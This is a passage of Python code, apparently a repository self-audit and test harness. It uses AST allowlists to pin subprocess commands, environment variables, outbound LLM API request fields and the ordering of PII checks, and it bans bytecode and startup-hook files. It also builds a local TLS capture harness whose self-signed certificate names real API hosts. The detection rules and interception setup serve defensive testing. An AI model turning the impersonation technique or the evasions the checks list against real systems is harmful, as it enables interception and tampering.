    run_shard_fn = next(
        (n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == "run_shard"),
        None,
    )
    if run_shard_fn is None:
        return [f"{rel_posix}: missing run_shard()"]

    expected_cmd_rhs = {
        "[sys.executable, '-m', 'unittest', *names]",
        "unittest_receipt.command(receipt, names)",
    }
    cmd_assigns: list[str] = []
    for node in ast.walk(run_shard_fn):
        if isinstance(node, ast.Assign):
            for t in node.targets:
                if isinstance(t, ast.Name) and t.id == "command":
                    rhs_src = ast.unparse(node.value)
                    cmd_assigns.append(rhs_src)
                    if rhs_src not in expected_cmd_rhs:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted run_shard command assignment {rhs_src!r}"
                        )
                elif isinstance(t, ast.Subscript) and isinstance(t.value, ast.Name) and t.value.id == "command":
                    findings.append(f"{rel_posix}:L{node.lineno}: forbidden mutation of command[...]")
        elif isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name) and node.target.id == "command":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden AnnAssign binding of command")
        elif isinstance(node, ast.NamedExpr) and isinstance(node.target, ast.Name) and node.target.id == "command":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden NamedExpr binding of command")
        elif isinstance(node, ast.AugAssign) and isinstance(node.target, ast.Name) and node.target.id == "command":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden augmented mutation of command")
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name) and node.func.value.id == "command":
                findings.append(f"{rel_posix}:L{node.lineno}: forbidden mutating call command.{node.func.attr}()")
        elif isinstance(node, (ast.MatchAs, ast.MatchStar)) and node.name == "command":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden MatchAs shadowing of command")
        elif isinstance(node, ast.MatchMapping) and node.rest == "command":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden MatchMapping shadowing of command")
        elif isinstance(node, ast.ExceptHandler) and node.name == "command":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden ExceptHandler shadowing of command")
        elif isinstance(node, ast.arg) and node.arg == "command":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden arg shadowing of command")
    if set(cmd_assigns) != expected_cmd_rhs or len(cmd_assigns) != 2:
        findings.append(
            f"{rel_posix}: run_shard() must bind command strictly via the 2 audited forms, got {cmd_assigns!r}"
        )
    if _count_name_bindings(run_shard_fn, "command") != 2:
        findings.append(
            f"{rel_posix}: run_shard() contains unallowlisted binding/rebind of `command` (total bindings != 2)"
        )

    # Exhaustive Load-context invariant on `command` inside `run_shard()` (closes `list.clear(command); list.extend(command, ...)`):
    # `command` may appear in Load context ONLY ONCE, strictly as `args[0]` of `subprocess.Popen(command, ...)`.
    popen_calls = [
        n for n in ast.walk(run_shard_fn)
        if isinstance(n, ast.Call)
        and isinstance(n.func, ast.Attribute)
        and isinstance(n.func.value, ast.Name)
        and n.func.value.id == "subprocess"
        and n.func.attr == "Popen"
        and n.args
        and isinstance(n.args[0], ast.Name)
        and n.args[0].id == "command"
    ]
    cmd_loads = [
        n for n in ast.walk(run_shard_fn)
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "command"
    ]
    if len(popen_calls) != 1 or len(cmd_loads) != 1 or cmd_loads[0] is not popen_calls[0].args[0]:
        findings.append(
            f"{rel_posix}: run_shard() must load `command` ONLY ONCE, strictly as args[0] of subprocess.Popen(command, ...)"
        )
    else:
        pc = popen_calls[0]
        if _has_star_args_or_kwargs(pc) or len(pc.args) != 1:
            findings.append(f"{rel_posix}:L{pc.lineno}: subprocess.Popen() must pass exact 1 positional arg and zero *args/**kwargs")
        allowed_popen_kws = frozenset({"cwd", "env", "stdout", "stderr", "text", "start_new_session"})
        for kw in pc.keywords:
            if kw.arg is None or kw.arg not in allowed_popen_kws:
                findings.append(
                    f"{rel_posix}:L{pc.lineno}: unallowlisted subprocess.Popen() kwarg {kw.arg!r} in run_shard()"
                )
    # Audit `env` in run_shard(): bound strictly once as `dict(os.environ, SPINE_TEST_WORKER=str(worker))`,
    # with exhaustive Load-context invariant: ONLY `env.pop('SPINE_TEST_RECEIPT_DIR', None)` and `Popen(..., env=env)`
    # (blocks `dict.update(env, ...)`, `env[...] = ...`, aliasing, and `os.environ` mutation)!
    _check_no_os_environ_mutation(tree, rel_posix, findings)
    env_assigns = [
        n for n in ast.walk(run_shard_fn)
        if isinstance(n, ast.Assign)
        and len(n.targets) == 1
        and isinstance(n.targets[0], ast.Name)
        and n.targets[0].id == "env"
        and ast.unparse(n.value) == "dict(os.environ, SPINE_TEST_WORKER=str(worker))"
    ]
    if len(env_assigns) != 1 or _count_name_bindings(run_shard_fn, "env") != 1:
        findings.append(
            f"{rel_posix}: run_shard() must bind `env = dict(os.environ, SPINE_TEST_WORKER=str(worker))` strictly once"
        )
    allowed_env_load_ids: set[int] = set()
    if len(popen_calls) == 1:
        for kw in popen_calls[0].keywords:
            if kw.arg == "env" and isinstance(kw.value, ast.Name) and kw.value.id == "env":
                allowed_env_load_ids.add(id(kw.value))
    for node in ast.walk(run_shard_fn):
        if (
            isinstance(node, ast.Call)
            and isinstance(node.func, ast.Attribute)
            and isinstance(node.func.value, ast.Name)
            and node.func.value.id == "env"
            and ast.unparse(node) == "env.pop('SPINE_TEST_RECEIPT_DIR', None)"
        ):
            allowed_env_load_ids.add(id(node.func.value))
    for node in ast.walk(run_shard_fn):
        if (
            isinstance(node, ast.Name)
            and isinstance(node.ctx, ast.Load)
            and node.id == "env"
            and id(node) not in allowed_env_load_ids
        ):
            findings.append(
                f"{rel_posix}:L{node.lineno}: forbidden Load/mutation/aliasing of `env` in run_shard()"
            )
    return findings


def audit_provider_source(
    source_text: str,
    rel_posix: str = "packages/spine/understand/provider.py",
) -> list[str]:
    """Closed positive AST allowlist on `provider.py`'s outbound request `headers` and `body` dicts (Finding 6a)."""
    findings = scan_python_source(source_text, rel_posix, tree_kind="packages", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    _check_exact_seam_imports(
        tree, rel_posix,
        gated_roots=frozenset({
            "socket", "http", "urllib", "subprocess",
            "packages.spine.understand.client", "stream_call",
        }),
        allowed_import_forms=frozenset(),
        allowed_from_forms=frozenset({
            (
                "packages.spine.understand.client",
                (
                    "ANTHROPIC", "OPENAI_COMPAT", "CallResult",
                    "_require_positive_int", "_require_positive_timeout", "stream_call",
                ),
            ),
        }),
        findings=findings,
    )

    # P0-4 B4.1 & B4.2: Pin module-level _HOST/_PATH/_VERSION AND total module-wide `stream_call` Load count == 2!
    expected_prov_consts = {
        "_HOST": "api.anthropic.com",
        "_PATH": "/v1/messages",
        "_VERSION": "2023-06-01",
    }
    for cname, expected_val in expected_prov_consts.items():
        c_assigns = [
            st for st in tree.body
            if isinstance(st, ast.Assign)
            and len(st.targets) == 1
            and isinstance(st.targets[0], ast.Name)
            and st.targets[0].id == cname
            and isinstance(st.value, ast.Constant)
            and st.value.value == expected_val
        ]
        if len(c_assigns) != 1 or _count_name_bindings(tree, cname) != 1:
            findings.append(f"{rel_posix}: {cname} must be defined strictly once as {expected_val!r}")

    allowed_stream_call_func_ids: set[int] = set()

    factory_rules: dict[str, tuple[frozenset[str], frozenset[str], frozenset[str]]] = {
        "make_anthropic_call": (
            frozenset({"x-api-key", "anthropic-version", "content-type"}),
            frozenset({"model", "max_tokens", "stream", "messages", "system"}),
            frozenset({"system"}),
        ),
        "make_openai_compat_call": (
            frozenset({"authorization", "content-type"}),
            frozenset({"model", "max_completion_tokens", "stream", "stream_options", "messages", "reasoning_effort"}),
            frozenset({"reasoning_effort"}),
        ),
    }

    for fn_name, (allowed_hdrs, allowed_body, allowed_body_subscripts) in factory_rules.items():
        fn = next(
            (n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == fn_name),
            None,
        )
        if fn is None:
            findings.append(f"{rel_posix}: missing {fn_name}()")
            continue

        # Pin host/port/path/tls defaults and forbid ANY rebinding inside the factory body (closes B4.2)!
        fn_body_mod = ast.Module(body=fn.body, type_ignores=[])
        kw_defaults = {
            arg.arg: (ast.unparse(d) if d is not None else None)
            for arg, d in zip(fn.args.kwonlyargs, fn.args.kw_defaults)
        }
        if fn_name == "make_anthropic_call":
            if kw_defaults.get("host") != "_HOST" or kw_defaults.get("port") != "443" or kw_defaults.get("tls") != "True":
                findings.append(f"{rel_posix}: make_anthropic_call defaults for host/port/tls drifted")
            for pnm in ("host", "port", "tls"):
                if _count_name_bindings(fn_body_mod, pnm) != 0:
                    findings.append(f"{rel_posix}: make_anthropic_call must never rebind `{pnm}`")
        else:
            if kw_defaults.get("port") != "443" or kw_defaults.get("path") != "'/v1/chat/completions'" or kw_defaults.get("tls") != "True":
                findings.append(f"{rel_posix}: make_openai_compat_call defaults for port/path/tls drifted")
            for pnm in ("host", "port", "path", "tls"):
                if _count_name_bindings(fn_body_mod, pnm) != 0:
                    findings.append(f"{rel_posix}: make_openai_compat_call must never rebind `{pnm}`")

        # Collect exact allowed Load ids for `headers` and `body`:
        #   1. `stream_call(..., headers=headers, body=body, ...)` exact Name kwargs
        #   2. `body["system"] = ...` / `body["reasoning_effort"] = ...` Subscript(Store).value
        allowed_hb_load_ids: set[int] = set()
        stream_calls = [
            n for n in ast.walk(fn)
            if isinstance(n, ast.Call) and isinstance(n.func, ast.Name) and n.func.id == "stream_call"
        ]
        if len(stream_calls) != 1:
            findings.append(f"{rel_posix}: {fn_name}() must contain exactly 1 stream_call() invocation")
        else:
            sc = stream_calls[0]
            allowed_stream_call_func_ids.add(id(sc.func))
            if sc.args or _has_star_args_or_kwargs(sc):
                findings.append(f"{rel_posix}:L{sc.lineno}: {fn_name} stream_call() must use keyword args only (no *args/**kwargs)")
            kw_map = {kw.arg: kw.value for kw in sc.keywords if kw.arg}
            expected_sc_args = (
                {
                    "host": "host", "port": "port", "path": "_PATH",
                    "headers": "headers", "body": "body", "on_progress": "on_progress",
                    "first_progress_seconds": "first_progress_seconds",
                    "hard_timeout_seconds": "hard_timeout_seconds",
                    "adapter": "ANTHROPIC", "tls": "tls",
                }
                if fn_name == "make_anthropic_call"
                else {
                    "host": "host", "port": "port", "path": "path",
                    "headers": "headers", "body": "body", "on_progress": "on_progress",
                    "first_progress_seconds": "first_progress_seconds",
                    "hard_timeout_seconds": "hard_timeout_seconds",
                    "adapter": "OPENAI_COMPAT", "tls": "tls",
                }
            )
            if set(kw_map.keys()) != set(expected_sc_args.keys()):
                findings.append(
                    f"{rel_posix}:L{sc.lineno}: {fn_name} stream_call() kwargs drifted: {sorted(kw_map.keys())}"
                )
            for k_exp, v_exp in expected_sc_args.items():
                val_node = kw_map.get(k_exp)
                if val_node is None or ast.unparse(val_node) != v_exp:
                    findings.append(
                        f"{rel_posix}:L{sc.lineno}: {fn_name} stream_call() must pass exact `{k_exp}={v_exp}`"
                    )
            h_node = kw_map.get("headers")
            b_node = kw_map.get("body")
            if isinstance(h_node, ast.Name) and h_node.id == "headers":
                allowed_hb_load_ids.add(id(h_node))
            if isinstance(b_node, ast.Name) and b_node.id == "body":
                allowed_hb_load_ids.add(id(b_node))

        audited_dict_assigns: dict[str, int] = {"headers": 0, "body": 0}

        def _audit_dict_rhs(target_name: str, val_node: ast.AST | None, lineno: int) -> None:
            allowed = allowed_hdrs if target_name == "headers" else allowed_body
            if not isinstance(val_node, ast.Dict):
                findings.append(
                    f"{rel_posix}:L{lineno}: {fn_name} `{target_name}` must be a static dict literal"
                )
                return
            audited_dict_assigns[target_name] += 1
            for k_node, v_node in zip(val_node.keys, val_node.values):
                if k_node is None:
                    findings.append(
                        f"{rel_posix}:L{lineno}: forbidden **unpack in {fn_name} `{target_name}`"
                    )
                    continue
                if not (isinstance(k_node, ast.Constant) and isinstance(k_node.value, str)):
                    findings.append(
                        f"{rel_posix}:L{lineno}: non-literal key in {fn_name} `{target_name}`"
                    )
                    continue
                if k_node.value.lower() not in allowed:
                    findings.append(
                        f"{rel_posix}:L{lineno}: unallowlisted {fn_name} `{target_name}` key {k_node.value!r}"
                    )
                if target_name == "body" and k_node.value == "stream_options":
                    if ast.unparse(v_node) != "{'include_usage': True}":
                        findings.append(
                            f"{rel_posix}:L{lineno}: stream_options must be exact {{'include_usage': True}}"
                        )

        def _audit_subscript_store(sub: ast.Subscript, lineno: int) -> None:
            if (
                isinstance(sub.value, ast.Name)
                and sub.value.id == "body"
                and isinstance(sub.slice, ast.Constant)
                and isinstance(sub.slice.value, str)
                and sub.slice.value in allowed_body_subscripts
            ):
                allowed_hb_load_ids.add(id(sub.value))
            else:
                tgt_nm = sub.value.id if isinstance(sub.value, ast.Name) else "?"
                findings.append(
                    f"{rel_posix}:L{lineno}: unallowlisted subscript store on {fn_name} `{tgt_nm}`"
                )

        for node in ast.walk(fn):
            if isinstance(node, ast.Assign):
                for t in node.targets:
                    if isinstance(t, ast.Name) and t.id in ("headers", "body"):
                        _audit_dict_rhs(t.id, node.value, node.lineno)
                    elif isinstance(t, ast.Subscript) and isinstance(t.value, ast.Name) and t.value.id in ("headers", "body"):
                        _audit_subscript_store(t, node.lineno)
                    elif _all_bound_names_in_node(t) & {"headers", "body"}:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden unpack binding of headers/body in {fn_name}"
                        )
            elif isinstance(node, ast.AnnAssign):
                if isinstance(node.target, ast.Name) and node.target.id in ("headers", "body"):
                    _audit_dict_rhs(node.target.id, node.value, node.lineno)
                elif isinstance(node.target, ast.Subscript) and isinstance(node.target.value, ast.Name) and node.target.value.id in ("headers", "body"):
                    _audit_subscript_store(node.target, node.lineno)
            elif isinstance(node, ast.NamedExpr) and isinstance(node.target, ast.Name) and node.target.id in ("headers", "body"):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden NamedExpr binding of `{node.target.id}` in {fn_name}"
                )
            elif isinstance(node, ast.AugAssign) and isinstance(node.target, ast.Name) and node.target.id in ("headers", "body"):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden augmented mutation of `{node.target.id}` in {fn_name}"
                )
            elif (
                (isinstance(node, (ast.MatchAs, ast.MatchStar)) and node.name in ("headers", "body"))
                or (isinstance(node, ast.MatchMapping) and node.rest in ("headers", "body"))
                or (isinstance(node, ast.ExceptHandler) and node.name in ("headers", "body"))
                or (isinstance(node, ast.arg) and node.arg in ("headers", "body"))
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden shadowing of headers/body in {fn_name}"
                )

        for req_var in ("headers", "body"):
            if audited_dict_assigns[req_var] < 1:
                findings.append(
                    f"{rel_posix}: {fn_name}() must have at least 1 audited static-dict assignment to `{req_var}`"
                )
            if _count_name_bindings(fn, req_var) != audited_dict_assigns[req_var]:
                findings.append(
                    f"{rel_posix}: {fn_name}() contains unallowlisted binding/rebind of `{req_var}`"
                )

        # Exhaustive Load-context check on `headers` and `body`: blocks dict.update(headers, ...),
        # `{**body, ...}`, ternary expressions, aliasing, and passing to helpers in ONE rule!
        for node in ast.walk(fn):
            if (
                isinstance(node, ast.Name)
                and isinstance(node.ctx, ast.Load)
                and node.id in ("headers", "body")
                and id(node) not in allowed_hb_load_ids
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden Load reference to `{node.id}` in {fn_name}()"
                )

    # Module-wide exhaustive `stream_call` Load check (closes B4.1 secondary stream_call inside _turns() or any helper!):
    all_stream_call_loads = [
        n for n in ast.walk(tree)
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "stream_call"
    ]
    if len(all_stream_call_loads) != 2 or {id(n) for n in all_stream_call_loads} != allowed_stream_call_func_ids:
        findings.append(
            f"{rel_posix}: module must reference `stream_call` ONLY at the 2 audited factory call sites (found {len(all_stream_call_loads)})"
        )
    return findings


def audit_pipeline_pii_source(
    source_text: str,
    rel_posix: str = "packages/spine/understand/pipeline.py",
) -> list[str]:
    """Closed AST audit on `pipeline.py` PII boundary ordering (P0-4 B4.12).

    Verifies:
      1. `_round_prompts` enforces `assert_no_person_data(_pii_view(built), [])` unconditionally BEFORE `return built`.
      2. `_run_pass` enforces `assert_no_person_data({} if lazy else _pii_view(prompts), input_refs)` unconditionally BEFORE `enter_understanding`.
      3. `_run_pass` NEVER calls `prompts(...)` directly (lazy callables MUST flow through `_round_prompts`!).
      4. Inside `_run_pass`'s `for round_ in ROUNDS:` loop, `built.update(_round_prompts(prompts, round_, claims))`
         runs unconditionally at top-level of the loop body BEFORE the inner dispatch loop calling `_spawn(call, step, built[step], slot)`.
      5. `_round_prompts` and `assert_no_person_data` are never shadowed or rebound.
    """
    findings: list[str] = []
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError as exc:
        return [f"{rel_posix}: syntax error ({exc})"]

    if _count_name_bindings(tree, "_round_prompts") != 1:
        findings.append(f"{rel_posix}: _round_prompts must be defined strictly once (never shadowed)")
    if _count_name_bindings(tree, "assert_no_person_data") != 1:
        findings.append(f"{rel_posix}: assert_no_person_data must be imported strictly once (never shadowed)")

    expected_pipeline_pii_calls = {
        "_round_prompts": ("assert_no_person_data(_pii_view(built), [])", "return built"),
        "_run_pass": (
            "assert_no_person_data({} if lazy else _pii_view(prompts), input_refs)",
            "enter_understanding",
        ),
    }
    fns: dict[str, ast.FunctionDef] = {}
    for fn_name, (expected_call_src, must_precede_token) in expected_pipeline_pii_calls.items():
        fn = next(
            (n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == fn_name),
            None,
        )
        if fn is None:
            findings.append(f"{rel_posix}: missing {fn_name}()")
            continue
        fns[fn_name] = fn
        pii_idx = None
        after_idx = None
        for idx_st, st in enumerate(fn.body):
            if (
                isinstance(st, ast.Expr)
                and isinstance(st.value, ast.Call)
                and ast.unparse(st.value) == expected_call_src
            ):
                pii_idx = idx_st
            if must_precede_token in ast.unparse(st):
                if after_idx is None:
                    after_idx = idx_st
        if pii_idx is None:
            findings.append(f"{rel_posix}::{fn_name} missing unconditional top-level `{expected_call_src}`")
        elif after_idx is None or pii_idx >= after_idx:
            findings.append(f"{rel_posix}::{fn_name} must enforce assert_no_person_data BEFORE {must_precede_token}")

    run_pass = fns.get("_run_pass")
    if run_pass is not None:
        # Forbid ANY direct call to `prompts(...)` inside `_run_pass` (closes B4.12!)
        for node in ast.walk(run_pass):
            if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id == "prompts":
                findings.append(
                    f"{rel_posix}:L{node.lineno}: _run_pass must NEVER invoke prompts(...) directly (must flow through _round_prompts)"
                )
        # Verify the `for round_ in ROUNDS:` loop calls `built.update(_round_prompts(prompts, round_, claims))`
        # unconditionally BEFORE any `_spawn(...)` call, and `_spawn` passes `built[step]`!
        rounds_loops = [
            st for st in run_pass.body
            if isinstance(st, ast.For)
            and isinstance(st.target, ast.Name)
            and st.target.id == "round_"
            and isinstance(st.iter, ast.Name)
            and st.iter.id == "ROUNDS"
        ]
        if len(rounds_loops) != 1:
            findings.append(f"{rel_posix}: _run_pass must contain exact 1 top-level `for round_ in ROUNDS:` loop")
        else:
            rl = rounds_loops[0]
            rp_idx = None
            spawn_idx = None
            for idx_st, st in enumerate(rl.body):
                if (
                    isinstance(st, ast.Expr)
                    and isinstance(st.value, ast.Call)
                    and ast.unparse(st.value) == "built.update(_round_prompts(prompts, round_, claims))"
                ):
                    rp_idx = idx_st
                if any(
                    isinstance(n, ast.Call) and isinstance(n.func, ast.Name) and n.func.id == "_spawn"
                    for n in ast.walk(st)
                ):
                    if spawn_idx is None:
                        spawn_idx = idx_st
            if rp_idx is None:
                findings.append(
                    f"{rel_posix}: `for round_ in ROUNDS:` missing unconditional `built.update(_round_prompts(prompts, round_, claims))`"
                )
            elif spawn_idx is None or rp_idx >= spawn_idx:
                findings.append(
                    f"{rel_posix}: `built.update(_round_prompts(...))` must run BEFORE `_spawn(...)`"
                )
            for node in ast.walk(run_pass):
                if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id == "_spawn":
                    if not (len(node.args) >= 3 and ast.unparse(node.args[2]) == "built[step]"):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: _spawn() must pass `built[step]` from `_round_prompts`"
                        )
        # P0-4: Exhaustive binding & Load invariant on `built` inside `_run_pass` (closes `built['u2'] = ...` after `_round_prompts`!):
        if _count_name_bindings(run_pass, "built") != 2:
            findings.append(f"{rel_posix}: _run_pass must bind `built` strictly twice (init + spend_ceiling)")
        allowed_built_load_ids: set[int] = set()
        for node in ast.walk(run_pass):
            if (
                isinstance(node, ast.Call)
                and isinstance(node.func, ast.Attribute)
                and isinstance(node.func.value, ast.Name)
                and node.func.value.id == "built"
                and ast.unparse(node) == "built.update(_round_prompts(prompts, round_, claims))"
            ):
                allowed_built_load_ids.add(id(node.func.value))
            elif (
                isinstance(node, ast.Subscript)
                and isinstance(node.ctx, ast.Load)
                and isinstance(node.value, ast.Name)
                and node.value.id == "built"
                and ast.unparse(node) == "built[step]"
            ):
                allowed_built_load_ids.add(id(node.value))
            elif (
                isinstance(node, ast.Call)
                and isinstance(node.func, ast.Name)
                and node.func.id == "_seal"
            ):
                for a in node.args:
                    if isinstance(a, ast.Name) and a.id == "built":
                        allowed_built_load_ids.add(id(a))
        for node in ast.walk(run_pass):
            if (
                isinstance(node, ast.Name)
                and isinstance(node.ctx, ast.Load)
                and node.id == "built"
                and id(node) not in allowed_built_load_ids
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden Load/mutation of `built` in _run_pass()"
                )
    return findings


def _scan_sourceless_bytecode_and_binaries(root: pathlib.Path, sub_dir: pathlib.Path) -> list[str]:
    """Ban .pyc/.pyo/.so/.pyd/.dylib outside __pycache__ AND sourceless .pyc inside __pycache__ (P0-3 B3.8)."""
    findings: list[str] = []
    if not sub_dir.exists():
        return findings
    for p in sorted(sub_dir.rglob("*")):
        if not p.is_file():
            continue
        rel = p.relative_to(root)
        suf = p.suffix.lower()
        if "__pycache__" in p.parts:
            if suf in (".pyc", ".pyo"):
                stem = p.name.split(".", 1)[0]
                src_py = p.parent.parent / f"{stem}.py"
                if not src_py.is_file():
                    findings.append(f"{rel.as_posix()}: sourceless bytecode without matching {stem}.py")
            elif suf in (".so", ".pyd", ".dylib"):
                findings.append(f"{rel.as_posix()}: forbidden binary extension inside __pycache__")
            continue
        if suf in (".pyc", ".pyo", ".so", ".pyd", ".dylib"):
            findings.append(f"{rel.as_posix()}: forbidden compiled/bytecode artifact outside __pycache__")
    return findings


def scan_packages_tree(root: pathlib.Path = REPO_ROOT) -> list[str]:
    findings: list[str] = []
    # Also forbid unexpected .pth / sitecustomize.py / usercustomize.py inside packages/
    pkg_dir = root / "packages"
    findings.extend(_scan_sourceless_bytecode_and_binaries(root, pkg_dir))
    for bad in sorted(pkg_dir.rglob("*")):
        if not bad.is_file() or "__pycache__" in bad.parts:
            continue
        rel = bad.relative_to(root)
        if rel.parts[:3] == ("packages", "spine", "tests"):
            continue
        if bad.suffix == ".pth" or bad.name in ("sitecustomize.py", "usercustomize.py"):
            findings.append(f"{rel.as_posix()}: forbidden startup hook file inside packages/")

    for path in iter_shipped_packages_python(root):
        rel_posix = path.relative_to(root).as_posix()
        findings.extend(
            scan_python_source(
                path.read_text(encoding="utf-8"),
                rel_posix,
                tree_kind="packages",
                forbid_test_imports=True,
            )
        )
    return findings


def scan_evals_tree(root: pathlib.Path = REPO_ROOT) -> list[str]:
    findings: list[str] = []
    # Closed allowlist of ALL shell / executable non-Python scripts under evals/
    evals_dir = root / "evals"
    findings.extend(_scan_sourceless_bytecode_and_binaries(root, evals_dir))
    if evals_dir.exists():
        for p in sorted(evals_dir.rglob("*")):
            if not p.is_file() or "__pycache__" in p.parts:
                continue
            rel_posix = p.relative_to(root).as_posix()
            is_shell_or_exec = (
                p.suffix.lower() in (".sh", ".bash", ".zsh", ".command")
                or (bool(p.stat().st_mode & 0o111) and p.suffix.lower() != ".py")
            )
            if is_shell_or_exec and rel_posix not in ALLOWED_EVALS_SHELL_SCRIPTS:
                findings.append(
                    f"{rel_posix}: unallowlisted shell/executable script under evals/"
                )
    for path in iter_evals_python(root):
        rel_posix = path.relative_to(root).as_posix()
        findings.extend(
            scan_python_source(
                path.read_text(encoding="utf-8"),
                rel_posix,
                tree_kind="evals",
                forbid_test_imports=True,
            )
        )
    # P0-3 B4.13: `packages/spine/tests/corpus_harness.py` is imported by 3 eval modules; scan it!
    corpus_harness_path = root / "packages" / "spine" / "tests" / "corpus_harness.py"
    if corpus_harness_path.exists():
        findings.extend(
            scan_python_source(
                corpus_harness_path.read_text(encoding="utf-8"),
                "packages/spine/tests/corpus_harness.py",
                tree_kind="evals",
                forbid_test_imports=True,
            )
        )
    run_evals_path = root / "evals" / "run_evals.py"
    if run_evals_path.exists():
        findings.extend(scan_run_evals_gates(run_evals_path.read_text(encoding="utf-8")))
    shards_path = root / "evals" / "statespec_shards.py"
    if shards_path.exists():
        findings.extend(audit_statespec_shards_source(shards_path.read_text(encoding="utf-8")))
    run62_path = root / "evals" / "tranche" / "run62.sh"
    if run62_path.exists():
        findings.extend(scan_run62_sh(run62_path.read_text(encoding="utf-8")))
    return findings


# ---------------------------------------------------------------------------
# 6. Real Local TLS Wire-Capture Harness (Exercises Production tls=True!)
# ---------------------------------------------------------------------------

def _generate_ephemeral_tls_cert(tmpdir: pathlib.Path) -> tuple[pathlib.Path, pathlib.Path]:
    cert_path = tmpdir / "server.crt"
    key_path = tmpdir / "server.key"
    cfg_path = tmpdir / "openssl.cnf"
    cfg_path.write_text(
        "[req]\n"
        "distinguished_name = dn\n"
        "x509_extensions = v3_req\n"
        "prompt = no\n"
        "[dn]\n"
        "CN = api.anthropic.com\n"
        "[v3_req]\n"
        "subjectAltName = DNS:api.anthropic.com,DNS:api.fireworks.ai,DNS:api.moonshot.ai,IP:127.0.0.1\n",
        encoding="utf-8",
    )
    subprocess.run(
        [
            "openssl", "req", "-x509", "-newkey", "rsa:2048",
            "-keyout", str(key_path), "-out", str(cert_path),
            "-days", "1", "-nodes", "-config", str(cfg_path),
        ],
        check=True,
        capture_output=True,
    )
    return cert_path, key_path


@contextmanager
def _local_tls_wire_capture(wire_kind: str):
    """In-process real TLS 1.2/1.3 wire capture over `socket.socketpair()`.

    Exercises REAL `http.client.HTTPSConnection` + REAL `ssl.SSLContext`
    handshake, SAN verification (`api.anthropic.com` / `api.fireworks.ai` /
    `api.moonshot.ai`), encrypted HTTP/1.1 POST framing, and SSE response
    streaming — with ZERO TCP port binds (works identically inside strict
    sandboxes and CI).
    """
    captured: list[dict] = []
    threads: list[threading.Thread] = []
    with tempfile.TemporaryDirectory() as td:
        cert_path, key_path = _generate_ephemeral_tls_cert(pathlib.Path(td))
        server_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        server_ctx.load_cert_chain(certfile=str(cert_path), keyfile=str(key_path))
        client_ctx = ssl.create_default_context(cafile=str(cert_path))

        def _handle(raw_server_sock: socket.socket) -> None:
            with raw_server_sock:
                with server_ctx.wrap_socket(raw_server_sock, server_side=True) as tls_conn:
                    tls_conn.settimeout(5.0)
                    buf = bytearray()
                    while b"\r\n\r\n" not in buf:
                        chunk = tls_conn.recv(65536)
                        if not chunk:
                            return
                        buf.extend(chunk)
                    head_raw, _, body_rest = buf.partition(b"\r\n\r\n")
                    head_lines = head_raw.decode("iso-8859-1").split("\r\n")
                    method, path, _ver = head_lines[0].split(" ", 2)
                    headers: dict[str, str] = {}
                    for ln in head_lines[1:]:
                        k, _, v = ln.partition(":")
                        headers[k.strip().lower()] = v.strip()
                    clen = int(headers.get("content-length", "0"))
                    body_buf = bytearray(body_rest)
                    while len(body_buf) < clen:
                        chunk = tls_conn.recv(65536)
                        if not chunk:
                            break
                        body_buf.extend(chunk)
                    body_json = json.loads(bytes(body_buf[:clen]).decode("utf-8"))
                    captured.append({
                        "method": method,
                        "path": path,
                        "headers": headers,
                        "body": body_json,
                        "tls_version": tls_conn.version(),
                    })
                    if wire_kind == "anthropic":
                        sse = (
                            'data: {"type":"message_start","message":{"model":"claude-fictional","usage":{"input_tokens":11,"output_tokens":1}}}\n\n'
                            'data: {"type":"content_block_delta","delta":{"type":"text_delta","text":"{\\"ok\\":true}"}}\n\n'
                            'data: {"type":"message_delta","delta":{"stop_reason":"end_turn"},"usage":{"output_tokens":4}}\n\n'
                            'data: {"type":"message_stop"}\n\n'
                        ).encode("utf-8")
                    else:
                        sse = (
                            'data: {"model":"fictional-compat","choices":[{"delta":{"content":"{\\"ok\\":true}"}}]}\n\n'
                            'data: {"model":"fictional-compat","usage":{"prompt_tokens":12,"completion_tokens":5},"choices":[]}\n\n'
                            'data: [DONE]\n\n'
                        ).encode("utf-8")
                    resp = (
                        b"HTTP/1.1 200 OK\r\n"
                        b"Content-Type: text/event-stream\r\n"
                        + f"Content-Length: {len(sse)}\r\n".encode("ascii")
                        + b"Connection: close\r\n\r\n"
                        + sse
                    )
                    tls_conn.sendall(resp)

        class _UnixPairSocket(socket.socket):
            """Real `socket.socket` over AF_UNIX socketpair that ignores TCP_NODELAY."""

            def setsockopt(self, level, optname, value, *args, **kwargs):
                if level == socket.IPPROTO_TCP and optname == socket.TCP_NODELAY:
                    return None
                return super().setsockopt(level, optname, value, *args, **kwargs)

        def _make_pair(timeout=None) -> socket.socket:
            raw_client, server_sock = socket.socketpair()
            client_sock = _UnixPairSocket(
                raw_client.family, raw_client.type, raw_client.proto,
                fileno=raw_client.detach(),
            )
            if timeout is not None:
                client_sock.settimeout(timeout)
            t = threading.Thread(target=_handle, args=(server_sock,), daemon=True)
            t.start()
            threads.append(t)
            return client_sock

        try:
            yield _make_pair, client_ctx, captured
        finally:
            for t in threads:
